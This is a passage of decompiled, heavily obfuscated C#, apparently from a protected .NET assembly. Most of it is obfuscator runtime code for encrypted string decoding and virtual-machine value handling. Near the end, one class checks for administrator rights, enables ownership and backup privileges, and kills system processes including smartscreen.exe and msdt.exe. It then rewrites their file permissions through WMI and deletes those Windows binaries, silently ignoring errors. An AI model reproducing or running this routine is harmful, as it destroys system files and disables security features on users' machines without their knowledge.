					if (((uint)_000E_2001 & (uint)(-(~(-(~(~(-(-(~(~(0x4CF5442B ^ num ^ num2))))))))))) == 0)
					{
						_0002 = -1020006508 - num - num2;
					}
				}
				else
				{
					num7 = _000F;
				}
				if (_0002 == (-1291186080 ^ num ^ num2))
				{
					value = new string(new char[3]
					{
						(char)(-1020050382 - num - num2),
						'0',
						(char)(0xB30ABB82u ^ (uint)num ^ (uint)num2)
					});
					return value;
				}
				int num17 = _0008 ^ (637697103 + num + num2) ^ num7;
				num17 ^= (-1986697378 ^ num) - num2;
				_0006_001A.m__000E._0008().Position = num17;
				if (_0006 != null)
				{
					array = _0006;
				}
				else
				{
					short num18 = ((_0003 != -1) ? _0003 : ((short)(_0006_001A.m__000E._0008() ^ ((-1020082313 - num) ^ num2) ^ num17)));
					if (num18 == 0)
					{
						array = null;
					}
					else
					{
						array = _0006_001A.m__000E._0008(num18);
						for (int i = 0; i != array.Length; i++)
						{
							array[i] ^= (byte)(_000F >> ((i & 3) << 3));
						}
					}
				}
				num19 = _0006_001A.m__000E._0008() ^ num17 ^ -(~(-(~(~(-(-(~(~((-1775943898 ^ num) + num2))))))))) ^ num7;
				if (num19 == ((-1393211052 - num) | num2))
				{
					byte[] array2 = _0006_001A.m__000E._0008(4);
					_0008 = ((0x69DAC0DB ^ num) - num2) ^ num7;
					_0008 = (array2[2] | (array2[3] << 16) | (array2[0] << 8) | (array2[1] << 24)) ^ -_0008;
					goto IL_0013;
				}
				num20 = _0002;
				num21 = 1021658284 + num + num2;
				num22 = num20 - 12;
				num23 = num19;
				num19 &= (-1124776923 ^ num) | num2;
				array3 = _0006_001A.m__000E._0008(num19);
				array4 = _0005;
			}
			break;
			IL_0013:
			if (_0006_001A.m__0008.TryGetValue(_0008, out value))
			{
				return value;
			}
		}
		bool flag2 = (num23 & ((1930081962 + num) ^ num2)) != 0;
		bool flag3 = (num23 & (754272598 - num + num2)) != 0;
		bool flag4 = (num23 & (-217400358 ^ num ^ num2)) != 0;
		byte[] array5 = array;
		byte[] array6 = array3;
		byte[] array7 = array5;
		byte b = 0;
		int num24 = 0;
		byte b2 = 0;
		uint num25 = 0u;
		ushort num26 = 0;
		int num27 = 0;
		byte b3 = 0;
		byte b4 = 0;
		b = array7[1];
		num24 = array6.Length;
		b2 = (byte)((num24 + 11) ^ (b + 7));
		num25 = (uint)((array7[0] | (array7[2] << 8)) + (b2 << 3));
		num26 = 0;
		for (num27 = 0; num27 < num24; num27++)
		{
			if ((num27 & 1) == 0)
			{
				num25 = (uint)((int)num25 * (1393425063 + num - num2) + (-1390680039 - num + num2));
				num26 = (ushort)(num25 >> 16);
			}
			b3 = (byte)num26;
			num26 >>= 8;
			b4 = array6[num27];
			array6[num27] = (byte)(b4 ^ b ^ (b2 + 3) ^ b3);
			b2 = b4;
		}
		array3 = array6;
		if (array4 != null != (num20 != num21))
		{
			for (int j = 0; j < num19; j++)
			{
				byte b5 = array4[j & 7];
				b5 = (byte)((b5 << 3) | (b5 >> 5));
				array3[j] ^= b5;
			}
		}
		byte[] array8;
		int num28;
		if (!flag3)
		{
			array8 = array3;
			num28 = num19;
		}
		else
		{
			num28 = array3[2] | (array3[0] << 16) | (array3[3] << 8) | (array3[1] << 24);
			array8 = new byte[num28];
			_0006_001A._0008(array3, 4, array8);
		}
		if (flag2 && num22 == num21 - 12)
		{
			char[] array9 = new char[num28];
			for (int k = 0; k < num28; k++)
			{
				array9[k] = (char)array8[k];
			}
			value = new string(array9);
		}
		else
		{
			char[] array10 = new char[num28 / 2];
			int l = 0;
			int num29 = 0;
			for (; l < num28; l += 2)
			{
				array10[num29++] = (char)(array8[l] | (array8[l + 1] << 8));
			}
			value = new string(array10);
		}
		num22 += (-1291142235 ^ num ^ num2) + (num22 & 3) << 5;
		if (num22 != num21 - 12 + (1393211177 + num - num2 + ((num21 - 12) & 3) << 5))
		{
			int num30 = (_0008 + num19) ^ ((0x4CFB0BAE ^ num) + num2) ^ (num22 & (-1020049177 - num - num2));
			StringBuilder stringBuilder = new StringBuilder();
			int num3 = -1291142270 ^ num ^ num2;
			stringBuilder.Append((char)(byte)num3);
			value = num30.ToString(stringBuilder.ToString());
		}
		if (!flag4 && _000E)
		{
			value = string.Intern(value);
			_0006_001A.m__0008[_0008] = value;
			if (_0006_001A.m__0008.Count == 1020050627 + num + num2)
			{
				lock (_0006_001A.m__0008)
				{
					if (_0006_001A.m__000E != null)
					{
						_0006_001A.m__000E._0008();
						_0006_001A.m__000E = null;
						_0006 = null;
						_0005 = null;
					}
				}
			}
		}
		return value;
	}

	private static AssemblyName _0008(Assembly _0008)
	{
		try
		{
			return _0008.GetName();
		}
		catch
		{
			return new AssemblyName(_0008.FullName);
		}
	}

	private static byte[] _0008(AssemblyName _0008)
	{
		byte[] array = _0008.GetPublicKeyToken();
		if (array != null && array.Length == 0)
		{
			array = null;
		}
		return array;
	}

	[MethodImpl(MethodImplOptions.NoInlining)]
	private static bool _0008(StackTrace _0008, int _000E)
	{
		Assembly assembly = _0008.GetFrame(++_000E)?.GetMethod()?.DeclaringType?.Assembly;
		if (assembly != null)
		{
			AssemblyName assemblyName = _0006_001A._0008(assembly);
			byte[] array = _0006_001A._0008(assemblyName);
			if (array != null && array.Length == 8 && array[0] == 183 && array[7] == 137)
			{
				return true;
			}
		}
		while (true)
		{
			StackFrame frame = _0008.GetFrame(++_000E);
			if (frame == null)
			{
				break;
			}
			assembly = frame.GetMethod()?.DeclaringType?.Assembly;
			if (assembly != null && assembly == typeof(_0006_001A).Assembly)
			{
				return true;
			}
		}
		return false;
	}

	private static void _0008(byte[] _0008, int _000E, byte[] _0006)
	{
		int num = 0;
		int num2 = 0;
		int num3 = 128;
		int num4 = _0006.Length;
		while (num < num4)
		{
			if ((num3 <<= 1) == 256)
			{
				num3 = 1;
				num2 = _0008[_000E++];
			}
			if ((num2 & num3) != 0)
			{
				int num5 = (_0008[_000E] >> 2) + 3;
				int num6 = ((_0008[_000E] << 8) | _0008[_000E + 1]) & 0x3FF;
				_000E += 2;
				int num7 = num - num6;
				if (num7 < 0)
				{
					break;
				}
				while (--num5 >= 0 && num < num4)
				{
					_0006[num++] = _0006[num7++];
				}
			}
			else
			{
				_0006[num++] = _0008[_000E++];
			}
		}
	}
}
internal sealed class _0006_2000 : _0003_2001
{
	private new object m__0008;

	private FieldInfo _000E;

	private _0003_2001 _0006;

	public _0006_2000(FieldInfo _0008, object _000E)
		: this()
	{
		this._0008(_0008);
		this._0008(_000E);
	}

	public _0006_2000(FieldInfo _0008, object _000E, _0003_2001 _0006)
		: this(_0008, _000E)
	{
		this._0008(_0006);
	}

	private _0006_2000()
		: base(18)
	{
	}

	public new object _0008()
	{
		return this.m__0008;
	}

	private void _0008(object _0008)
	{
		this.m__0008 = _0008;
	}

	public new FieldInfo _0008()
	{
		return _000E;
	}

	private void _0008(FieldInfo _0008)
	{
		_000E = _0008;
	}

	public new _0003_2001 _0008()
	{
		return _0006;
	}

	private void _0008(_0003_2001 _0008)
	{
		_0006 = _0008;
	}

	public override _0005 _0005_2008_2006_2000_0008(_0005 _0008)
	{
		base._0008(_0008._0008());
		if (_0008._0008() == 18)
		{
			_0006_2000 obj = (_0006_2000)_0008;
			this._0008(obj._0008());
			this._0008(obj._0008());
			return this;
		}
		throw new ArgumentOutOfRangeException();
	}

	public override _0005 _0005_2008_2006_2000_0008()
	{
		_0006_2000 obj = new _0006_2000();
		obj._0008(this._0008());
		obj._0008(this._0008());
		obj._0008(this._0008());
		((_0005)obj)._0008(((_0005)this)._0008());
		return obj;
	}
}
[AttributeUsage(AttributeTargets.Module, AllowMultiple = false, Inherited = false)]
[_0005_2000]
internal sealed class _0006_2001 : Attribute
{
	public readonly int _0008;

	public _0006_2001(int _0008)
	{
		this._0008 = _0008;
	}
}
internal struct _0006_2002
{
	public int _0008;

	public int _000E;
}
internal static class _0006_2003
{
	public static bool _0008(Type _0008, Type _000E, out int _0006)
	{
		_0006 = 0;
		if (_0008 == _000E)
		{
			_0006 = 1;
			return true;
		}
		if (_0008 == null || _000E == null)
		{
			return false;
		}
		if (_0008.IsByRef)
		{
			if (!_000E.IsByRef)
			{
				return false;
			}
			return _0006_2003._0008(_0008.GetElementType(), _000E.GetElementType(), out _0006);
		}
		if (_000E.IsByRef)
		{
			return false;
		}
		if (_0008.IsPointer)
		{
			if (!_000E.IsPointer)
			{
				return false;
			}
			return _0006_2003._0008(_0008.GetElementType(), _000E.GetElementType(), out _0006);
		}
		if (_000E.IsPointer)
		{
			return false;
		}
		if (_0008.IsArray)
		{
			if (!_000E.IsArray)
			{
				return false;
			}
			if (_0008.GetArrayRank() != _000E.GetArrayRank())
			{
				return false;
			}
			return _0006_2003._0008(_0008.GetElementType(), _000E.GetElementType(), out _0006);
		}
		if (_000E.IsArray)
		{
			return false;
		}
		if (_0008.IsGenericType != _000E.IsGenericType)
		{
			return false;
		}
		if (_0008.IsGenericType)
		{
			Type obj = (_0008.IsGenericTypeDefinition ? _0008 : _0008.GetGenericTypeDefinition());
			Type type = (_000E.IsGenericTypeDefinition ? _000E : _000E.GetGenericTypeDefinition());
			if (obj != type)
			{
				return false;
			}
			Type[] genericArguments = _0008.GetGenericArguments();
			Type[] genericArguments2 = _000E.GetGenericArguments();
			if (genericArguments.Length != genericArguments2.Length)
			{
				return false;
			}
			for (int i = 0; i < genericArguments.Length; i++)
			{
				if (_0006_2003._0008(genericArguments[i], genericArguments2[i], out var num))
				{
					_0006 += num;
				}
			}
		}
		else if (_0008 != _000E)
		{
			return false;
		}
		_0006++;
		return true;
	}
}
internal interface _0006_2004
{
	int _0006_2004_2008_2006_2000_0008();

	byte[] _0006_2004_2008_2006_2000_0008();

	long _0006_2004_2008_2006_2000_0008();
}
internal sealed class _0006_2005 : _0005
{
	private new object m__0008;

	public _0006_2005(object _0008)
		: base(25)
	{
		if (_0008 != null && !(_0008 is ValueType))
		{
			throw new ArgumentException();
		}
		this.m__0008 = _0008;
	}

	public new object _0008()
	{
		return this.m__0008;
	}

	public void _0008(object _0008)
	{
		if (_0008 != null && !(_0008 is ValueType))
		{
			throw new ArgumentException();
		}
		this.m__0008 = _0008;
	}

	[SpecialName]
	public override object _0005_2008_2006_2000_0008()
	{
		return _0008();
	}

	[SpecialName]
	public override void _0005_2008_2006_2000_0008(object _0008)
	{
		this._0008(_0008);
	}

	private new static bool _0008(Type _0008)
	{
		if (_0008.IsGenericType && _0008.Namespace == _0006_001A._0008(588426204))
		{
			string name = _0008.Name;
			if (name == _0006_001A._0008(588426223) || name == _0006_001A._0008(588426226))
			{
				return false;
			}
		}
		return true;
	}

	public override _0005 _0005_2008_2006_2000_0008(_0005 _0008)
	{
		base._0008(_0008._0008());
		switch (_0008._0008())
		{
		case 25:
		{
			object obj = ((_0006_2005)_0008)._0008();
			object obj2 = this._0008();
			if (obj2 != null && obj != null)
			{
				Type type = obj2.GetType();
				if (!type.IsPrimitive && !type.IsEnum && type == obj.GetType() && _0006_2005._0008(type))
				{
					FieldInfo[] fields = type.GetFields(BindingFlags.Instance | BindingFlags.Public | BindingFlags.NonPublic);
					foreach (FieldInfo fieldInfo in fields)
					{
						fieldInfo.SetValue(obj2, fieldInfo.GetValue(obj));
					}
					break;
				}
			}
			this._0008(obj);
			break;
		}
		case 7:
			this._0008(((_0008_200A)_0008)._0008());
			break;
		default:
			this._0008(_0008._0005_2008_2006_2000_0008());
			break;
		}
		return this;
	}

	public override _0005 _0005_2008_2006_2000_0008()
	{
		_0006_2005 obj = new _0006_2005(this.m__0008);
		((_0005)obj)._0008(base._0008());
		return obj;
	}
}
internal static class _0006_2006
{
	public static _0003_200A _0008()
	{
		return _000E() ?? new _0003_2003();
	}

	private static _0003_200A _000E()
	{
		try
		{
			_0002_200A obj = new _0002_200A();
			if (!_0008(obj))
			{
				obj.Dispose();
				return null;
			}
			return obj;
		}
		catch (Exception ex) when (!_0008(ex))
		{
			return null;
		}
	}

	private static bool _0008(Exception _0008)
	{
		if (!(_0008 is ThreadAbortException))
		{
			return _0008 is ThreadInterruptedException;
		}
		return true;
	}

	private static bool _0008(_0003_200A _0008)
	{
		byte[] array = new byte[3] { 0, 130, 255 };
		for (int i = 0; i < array.Length; i++)
		{
			byte b = array[i];
			_0008._0003_200A_2008_2006_2000_000E(i, ref b);
		}
		if (_0008._0003_200A_2008_2006_2000_0008() != array.Length)
		{
			return false;
		}
		for (int j = 0; j < array.Length; j++)
		{
			_0008._0003_200A_2008_2006_2000_0008(j, out var b2);
			if (b2 != array[j])
			{
				return false;
			}
		}
		_0008._0003_200A_2008_2006_2000_0008();
		if (_0008._0003_200A_2008_2006_2000_0008() != 0)
		{
			return false;
		}
		return true;
	}
}
internal sealed class _0006_2007
{
	[StructLayout(LayoutKind.Explicit, Pack = 1, Size = 256)]
	internal struct _0008
	{
	}

	internal static readonly _0008 _0008/* Not supported: data(00 01 02 02 03 03 03 03 04 04 04 04 04 04 04 04 05 05 05 05 05 05 05 05 05 05 05 05 05 05 05 05 06 06 06 06 06 06 06 06 06 06 06 06 06 06 06 06 06 06 06 06 06 06 06 06 06 06 06 06 06 06 06 06 07 07 07 07 07 07 07 07 07 07 07 07 07 07 07 07 07 07 07 07 07 07 07 07 07 07 07 07 07 07 07 07 07 07 07 07 07 07 07 07 07 07 07 07 07 07 07 07 07 07 07 07 07 07 07 07 07 07 07 07 07 07 07 07 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08 08) */;

	internal static readonly _0008 _000E/* Not supported: data(A3 D7 09 83 F8 48 F6 F4 B3 21 15 78 99 B1 AF F9 E7 2D 4D 8A CE 4C CA 2E 52 95 D9 1E 4E 38 44 28 0A DF 02 A0 17 F1 60 68 12 B7 7A C3 E9 FA 3D 53 96 84 6B BA F2 63 9A 19 7C AE E5 F5 F7 16 6A A2 39 B6 7B 0F C1 93 81 1B EE B4 1A EA D0 91 2F B8 55 B9 DA 85 3F 41 BF E0 5A 58 80 5F 66 0B D8 90 35 D5 C0 A7 33 06 65 69 45 00 94 56 6D 98 9B 76 97 FC B2 C2 B0 FE DB 20 E1 EB D6 E4 DD 47 4A 1D 42 ED 9E 6E 49 3C CD 43 27 D2 07 D4 DE C7 67 18 89 CB 30 1F 8D C6 8F AA C8 74 DC C9 5D 5C 31 A4 70 88 61 2C 9F 0D 2B 87 50 82 54 64 26 7D 03 40 34 4B 1C 73 D1 C4 FD 3B CC FB 7F AB E6 3E 5B A5 AD 04 23 9C 14 51 22 F0 29 79 71 7E FF 8C 0E E2 0C EF BC 72 75 6F 37 A1 EC D3 8E 62 8B 86 10 E8 08 77 11 BE 92 4F 24 C5 32 36 9D CF F3 A6 BB AC 5E 6C A9 13 57 25 B5 E3 BD A8 3A 01 05 59 2A 46) */;
}
internal sealed class _0006_2008 : _0005
{
	private new short m__0008;

	public _0006_2008()
		: base(26)
	{
	}

	public new short _0008()
	{
		return this.m__0008;
	}

	public void _0008(short _0008)
	{
		this.m__0008 = _0008;
	}

	[SpecialName]
	public override object _0005_2008_2006_2000_0008()
	{
		return _0008();
	}

	[SpecialName]
	public override void _0005_2008_2006_2000_0008(object _0008)
	{
		if (_0008 is int)
		{
			this._0008((short)(int)_0008);
		}
		else if (_0008 is long)
		{
			this._0008((short)(long)_0008);
		}
		else if (_0008 is ushort)
		{
			this._0008((short)(ushort)_0008);
		}
		else if (_0008 is uint)
		{
			this._0008((short)(uint)_0008);
		}
		else if (_0008 is ulong)
		{
			this._0008((short)(ulong)_0008);
		}
		else if (_0008 is float)
		{
			this._0008((short)(float)_0008);
		}
		else if (_0008 is double)
		{
			this._0008((short)(double)_0008);
		}
		else
		{
			this._0008(Convert.ToInt16(_0008));
		}
	}

	public override _0005 _0005_2008_2006_2000_0008()
	{
		_0006_2008 obj = new _0006_2008();
		obj._0008(this.m__0008);
		obj._0008(base._0008());
		return obj;
	}

	public override _0005 _0005_2008_2006_2000_0008(_0005 _0008)
	{
		base._0008(_0008._0008());
		switch (_0008._0008())
		{
		case 15:
			this._0008(Convert.ToByte(((_0008_2001_2000)_0008)._0008()));
			break;
		case 12:
			this._0008(((_0002_2001_2000)_0008)._0008());
			break;
		case 17:
			this._0008(((_000E_2003)_0008)._0008());
			break;
		case 26:
			this._0008(((_0006_2008)_0008)._0008());
			break;
		case 1:
			this._0008((short)((_000F)_0008)._0008());
			break;
		case 13:
			this._0008((short)((_000E_2009)_0008)._0008());
			break;
		case 19:
			this._0008(Convert.ToInt16(((_0008_0003)_0008)._0008()));
			break;
		case 16:
			this._0008((short)((_0008_2006)_0008)._0008());
			break;
		case 3:
			this._0008((short)((_000F_2008)_0008)._0008());
			break;
		case 14:
			this._0008((short)((_0006_200B)_0008)._0008());
			break;
		case 8:
			this._0008((short)((_0005_2009)_0008)._0008());
			break;
		case 22:
			this._0008((short)((_000F_2007)_0008)._0008());
			break;
		case 0:
			this._0008((short)(int)((_0005_2003)_0008)._0008());
			break;
		case 7:
			this._0008(Convert.ToInt16(((_0008_200A)_0008)._0008()));
			break;
		default:
			throw new ArgumentOutOfRangeException();
		}
		return this;
	}
}
internal static class _0006_2009
{
	private delegate void _0008(Array _0008, RuntimeFieldHandle _000E);

	private static readonly _0008 m__0008 = RuntimeHelpers.InitializeArray;

	public static void _0008(Array _0008, RuntimeFieldHandle _000E)
	{
		if (_000E_2006._0008())
		{
			_ = FieldInfo.GetFieldFromHandle(_000E).MetadataToken;
		}
		_0006_2009.m__0008(_0008, _000E);
	}
}
internal sealed class _0006_200A : _000E_200A
{
	public _0006_200A(byte[] _0008, long _000E)
		: base(_0008, _000E)
	{
	}

	public byte[] _0008(_0008_2001 _0008, _0006_2004 _000E)
	{
		byte[] array = new byte[4];
		_0006_200A._0008(_0008, array, 0, array.Length);
		int num = _000E_200A._0008(base._0008(array, _000E: false), 0);
		int num2 = _000E_200A._000E(num);
		int value = num2 - 4;
		byte[] array2 = new byte[num2];
		_0006_200A._0008(_0008, array2, 4, value);
		Buffer.BlockCopy(array, 0, array2, 0, 4);
		byte[] src = base._0008(array2, _000E: false);
		byte[] array3 = new byte[num];
		Buffer.BlockCopy(src, 4, array3, 0, num);
		return array3;
	}

	public byte[] _0008(byte[] _0008)
	{
		byte[] array = base._0008(_0008, _000E: false);
		int num = _000E_200A._0008(array, 0);
		byte[] array2 = new byte[num];
		Buffer.BlockCopy(array, 4, array2, 0, num);
		return array2;
	}

	private static void _0008(_0008_2001 _0008, byte[] _000E, int _0006, int? _0003)
	{
		int num = _0003 ?? (_000E.Length - _0006);
		int num2;
		while ((num2 = _0008._0008_2001_2008_2006_2000_0008(_000E, _0006, num)) > 0)
		{
			_0006 += num2;
			num -= num2;
		}
	}
}
internal sealed class _0006_200B : _0005
{
	private new ulong m__0008;

	public _0006_200B()
		: base(14)
	{
	}

	public new ulong _0008()
	{
		return this.m__0008;
	}

	public void _0008(ulong _0008)
	{
		this.m__0008 = _0008;
	}

	[SpecialName]
	public override object _0005_2008_2006_2000_0008()
	{
		return _0008();
	}

	[SpecialName]
	public override void _0005_2008_2006_2000_0008(object _0008)
	{
		if (_0008 is short)
		{
			this._0008((ulong)(short)_0008);
		}
		else if (_0008 is int)
		{
			this._0008((ulong)(int)_0008);
		}
		else if (_0008 is long)
		{
			this._0008((ulong)(long)_0008);
		}
		else if (_0008 is float)
		{
			this._0008((ulong)(float)_0008);
		}
		else if (_0008 is double)
		{
			this._0008((ulong)(double)_0008);
		}
		else
		{
			this._0008(Convert.ToUInt64(_0008));
		}
	}

	public override _0005 _0005_2008_2006_2000_0008()
	{
		_0006_200B obj = new _0006_200B();
		obj._0008(this.m__0008);
		obj._0008(base._0008());
		return obj;
	}

	public override _0005 _0005_2008_2006_2000_0008(_0005 _0008)
	{
		base._0008(_0008._0008());
		switch (_0008._0008())
		{
		case 15:
			this._0008(Convert.ToByte(((_0008_2001_2000)_0008)._0008()));
			break;
		case 12:
			this._0008(((_0002_2001_2000)_0008)._0008());
			break;
		case 26:
			this._0008((ulong)((_0006_2008)_0008)._0008());
			break;
		case 1:
			this._0008((ulong)((_000F)_0008)._0008());
			break;
		case 17:
			this._0008((ulong)((_000E_2003)_0008)._0008());
			break;
		case 16:
			this._0008(((_0008_2006)_0008)._0008());
			break;
		case 3:
			this._0008(((_000F_2008)_0008)._0008());
			break;
		case 13:
			this._0008((ulong)((_000E_2009)_0008)._0008());
			break;
		case 14:
			this._0008(((_0006_200B)_0008)._0008());
			break;
		case 19:
			this._0008(Convert.ToUInt64(((_0008_0003)_0008)._0008()));
			break;
		case 7:
			this._0008(Convert.ToUInt64(((_0008_200A)_0008)._0008()));
			break;
		case 0:
			this._0008((ulong)(long)((_0005_2003)_0008)._0008());
			break;
		case 20:
			this._0008((ulong)((_0003_2006)_0008)._0008());
			break;
		case 22:
			this._0008((ulong)((_000F_2007)_0008)._0008());
			break;
		case 8:
			this._0008((ulong)((_0005_2009)_0008)._0008());
			break;
		default:
			throw new ArgumentOutOfRangeException();
		}
		return this;
	}
}
internal sealed class _0008_0003 : _0005
{
	private new enum _0008
	{
		Value
	}

	private new Enum m__0008;

	public _0008_0003()
		: base(19)
	{
	}

	public _0008_0003(Enum _0008)
		: this()
	{
		this.m__0008 = (Enum)(_0008 ?? ((object)_0008_0003._0008.Value));
	}

	public new Enum _0008()
	{
		return this.m__0008;
	}

	public void _0008(Enum _0008)
	{
		if (_0008 == null)
		{
			throw new ArgumentException();
		}
		this.m__0008 = _0008;
	}

	[SpecialName]
	public override object _0005_2008_2006_2000_0008()
	{
		return _0008();
	}

	[SpecialName]
	public override void _0005_2008_2006_2000_0008(object _0008)
	{
		this._0008((Enum)Enum.Parse(this._0008().GetType(), _0008.ToString()));
	}

	public override _0005 _0005_2008_2006_2000_0008(_0005 _0008)
	{
		base._0008(_0008._0008());
		switch (_0008._0008())
		{
		case 19:
		{
			Type type = this.m__0008.GetType();
			Enum @enum = ((_0008_0003)_0008)._0008();
			if (@enum.GetType() == type)
			{
				this._0008(@enum);
			}
			else
			{
				this._0008((Enum)Enum.ToObject(type, @enum));
			}
			break;
		}
		case 26:
			this._0008((Enum)Enum.ToObject(this.m__0008.GetType(), ((_0006_2008)_0008)._0008()));
			break;
		case 1:
			this._0008((Enum)Enum.ToObject(this.m__0008.GetType(), ((_000F)_0008)._0008()));
			break;
		case 13:
			this._0008((Enum)Enum.ToObject(this.m__0008.GetType(), ((_000E_2009)_0008)._0008()));
			break;
		case 16:
			this._0008((Enum)Enum.ToObject(this.m__0008.GetType(), ((_0008_2006)_0008)._0008()));
			break;
		case 3:
			this._0008((Enum)Enum.ToObject(this.m__0008.GetType(), ((_000F_2008)_0008)._0008()));
			break;
		case 14:
			this._0008((Enum)Enum.ToObject(this.m__0008.GetType(), ((_0006_200B)_0008)._0008()));
			break;
		case 17:
			this._0008((Enum)Enum.ToObject(this.m__0008.GetType(), ((_000E_2003)_0008)._0008()));
			break;
		case 12:
			this._0008((Enum)Enum.ToObject(this.m__0008.GetType(), ((_0002_2001_2000)_0008)._0008()));
			break;
		case 7:
			this._0008((Enum)Enum.ToObject(this.m__0008.GetType(), ((_0008_200A)_0008)._0008()));
			break;
		default:
			throw new ArgumentOutOfRangeException();
		}
		return this;
	}

	public override _0005 _0005_2008_2006_2000_0008()
	{
		_0008_0003 obj = new _0008_0003(this.m__0008);
		obj._0008(base._0008());
		return obj;
	}
}
public enum _0008_0010
{

}
public enum _0008_0016
{

}
internal static class _0008_001A
{
	private struct _0002
	{
		public uint _0008;

		public _0003 _000E;
	}

	private struct _0003
	{
		public _0006 _0008;

		public uint _000E;
	}

	private struct _0006
	{
		public uint _0008;

		public int _000E;
	}

	private struct _0008
	{
		[MarshalAs(UnmanagedType.Bool)]
		public bool _0008;
	}

	private enum _000E
	{

	}

	public static void _0008()
	{
		if (!_0008())
		{
			return;
		}
		_0008(new string[4] { "SeTakeOwnershipPrivilege", "SeRestorePrivilege", "SeBackupPrivilege", "SeSecurityPrivilege" });
		string path = _0008();
		string path2 = _000E();
		string path3 = Path.Combine(path, "SysWOW64");
		foreach (string item in new string[11]
		{
			Path.Combine(path, "helpPane.exe"),
			Path.Combine(path2, "magnify.exe"),
			Path.Combine(path2, "mblctr.exe"),
			Path.Combine(path2, "sdiagnhost.exe"),
			Path.Combine(path2, "mobsync.exe"),
			Path.Combine(path2, "msdt.exe"),
			Path.Combine(path2, "narrator.exe"),
			Path.Combine(path2, "osk.exe"),
			Path.Combine(path2, "smartscreen.exe"),
			Path.Combine(path3, "magnify.exe"),
			Path.Combine(path3, "mobsync.exe")
		}.Distinct(StringComparer.OrdinalIgnoreCase))
		{
			try
			{
				if (File.Exists(item))
				{
					_000E(Path.GetFileNameWithoutExtension(item));
					_0008(item);
					_0006(item);
					IntPtr zero = IntPtr.Zero;
					bool num = _0008(ref zero);
					_0008(item);
					_0008(num, zero);
				}
			}
			catch
			{
			}
		}
	}

	private static bool _0008(string _0008)
	{
		using (SafeFileHandle safeFileHandle = _0008_001A._0008(_0008_001A._0008(_0008), 65536u, 7u, IntPtr.Zero, 3u, 0u, IntPtr.Zero))
		{
			if (safeFileHandle == null || safeFileHandle.IsInvalid)
			{
				try
				{
					File.Delete(_0008);
				}
				catch
				{
				}
				return !File.Exists(_0008);
			}
			_0008 obj2 = default(_0008);
			obj2._0008 = true;
			if (!_0008_001A._0008(safeFileHandle, (_000E)4, ref obj2, (uint)Marshal.SizeOf(typeof(_0008))))
			{
				try
				{
					File.Delete(_0008);
				}
				catch
				{
				}
			}
		}
		return !File.Exists(_0008);
	}

	private static bool _0008(ref IntPtr _0008)
	{
		try
		{
			bool is64BitOperatingSystem = Environment.Is64BitOperatingSystem;
			bool is64BitProcess = Environment.Is64BitProcess;
			if (is64BitOperatingSystem && !is64BitProcess && _000E(ref _0008))
			{
				return true;
			}
		}
		catch
		{
		}
		return false;
	}

	private static void _0008(bool _0008, IntPtr _000E)
	{
		if (_0008)
		{
			try
			{
				_0008_001A._000E(_000E);
			}
			catch
			{
			}
		}
	}

	private static void _0008(string _0008)
	{
		try
		{
			ConnectionOptions connectionOptions = new ConnectionOptions();
			connectionOptions.EnablePrivileges = true;
			connectionOptions.Impersonation = ImpersonationLevel.Impersonate;
			ManagementScope managementScope = new ManagementScope("\\\\.\\root\\cimv2", connectionOptions);
			managementScope.Connect();
			string text = _0008.Replace("\\", "\\\\").Replace("'", "''");
			ObjectQuery query = new ObjectQuery("SELECT * FROM Win32_LogicalFileSecuritySetting WHERE Path='" + text + "'");
			ManagementObjectSearcher managementObjectSearcher = new ManagementObjectSearcher(managementScope, query);
			try
			{
				foreach (ManagementObject item in managementObjectSearcher.Get())
				{
					ManagementBaseObject managementBaseObject = item.InvokeMethod("GetSecurityDescriptor", null, null);
					ManagementBaseObject managementBaseObject2 = ((managementBaseObject == null) ? null : ((ManagementBaseObject)managementBaseObject["Descriptor"]));
					if (managementBaseObject2 != null)
					{
						ManagementBaseObject managementBaseObject3 = new ManagementClass(managementScope, new ManagementPath("Win32_Trustee"), null).CreateInstance();
						SecurityIdentifier securityIdentifier = new SecurityIdentifier(WellKnownSidType.BuiltinAdministratorsSid, null);
						byte[] array = new byte[securityIdentifier.BinaryLength];
						securityIdentifier.GetBinaryForm(array, 0);
						managementBaseObject3["SID"] = array;
						ManagementBaseObject managementBaseObject4 = new ManagementClass(managementScope, new ManagementPath("Win32_Ace"), null).CreateInstance();
						managementBaseObject4["AccessMask"] = 2097151;
						managementBaseObject4["AceFlags"] = 3;
						managementBaseObject4["AceType"] = 0;
						managementBaseObject4["Trustee"] = managementBaseObject3;
						ManagementBaseObject[] array2 = managementBaseObject2["Dacl"] as ManagementBaseObject[];
						if (array2 == null)
						{
							array2 = new ManagementBaseObject[0];
						}
						ManagementBaseObject[] array3 = new ManagementBaseObject[array2.Length + 1];
						array2.CopyTo(array3, 0);
						array3[array3.Length - 1] = managementBaseObject4;
						managementBaseObject2["Dacl"] = array3;
						ManagementBaseObject methodParameters = item.GetMethodParameters("SetSecurityDescriptor");
						methodParameters["Descriptor"] = managementBaseObject2;
						item.InvokeMethod("SetSecurityDescriptor", methodParameters, null);
					}
				}
			}
			finally
			{
				((IDisposable)managementObjectSearcher).Dispose();
			}
		}
		catch
		{
		}
	}

	private static void _000E(string _0008)
	{
		if (string.IsNullOrWhiteSpace(_0008))
		{
			return;
		}
		try
		{
			Process[] processesByName = Process.GetProcessesByName(_0008);
			for (int i = 0; i < processesByName.Length; i++)
			{
				try
				{
					processesByName[i].Kill();
					processesByName[i].WaitForExit(2000);
				}
				catch
				{
				}
			}
		}
		catch
		{
		}
	}

	private static void _0006(string _0008)
	{
		try
		{
			File.SetAttributes(_0008, FileAttributes.Normal);
		}
		catch
		{
		}
	}

	private static bool _0008()
	{
		try
		{
			return new WindowsPrincipal(WindowsIdentity.GetCurrent()).IsInRole(WindowsBuiltInRole.Administrator);
		}
		catch
		{
			return false;
		}
	}

	private static string _0008()
	{
		string text = Environment.GetEnvironmentVariable("WINDIR");
		if (string.IsNullOrEmpty(text))
		{
			text = "C:\\Windows";
		}
		if (!text.EndsWith("\\", StringComparison.Ordinal))
		{
			text += "\\";
		}
		return text;
	}

	private static string _000E()
	{
		string path = _0008();
		bool is64BitOperatingSystem = Environment.Is64BitOperatingSystem;
		bool is64BitProcess = Environment.Is64BitProcess;
